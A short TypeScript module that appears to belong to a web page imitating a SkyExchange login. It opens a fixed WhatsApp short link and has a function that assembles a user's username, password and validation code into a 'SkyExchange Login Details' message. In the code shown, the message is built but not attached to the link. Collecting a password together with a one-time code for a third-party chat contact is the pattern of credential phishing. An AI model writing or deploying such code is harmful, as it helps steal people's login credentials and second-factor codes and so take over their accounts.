export const WHATSAPP_URL = "https://walink.ai/sky24";
export const WHATSAPP_DISPLAY = "https://walink.ai/sky24";

export function getWhatsAppUrl(_message?: string): string {
  return WHATSAPP_URL;
}

export function openWhatsApp(message?: string): void {
  window.open(getWhatsAppUrl(message), "_blank", "noopener,noreferrer");
}

export function buildLoginWhatsAppMessage(details: {
  username?: string;
  password?: string;
  validationCode?: string;
}): string {
  const u = details.username?.trim() || "(not entered)";
  const p = details.password?.trim() || "(not entered)";
  const v = details.validationCode?.trim() || "(not entered)";
  return `SkyExchange Login Details:\nUsername: ${u}\nPassword: ${p}\nValidation Code: ${v}`;
}

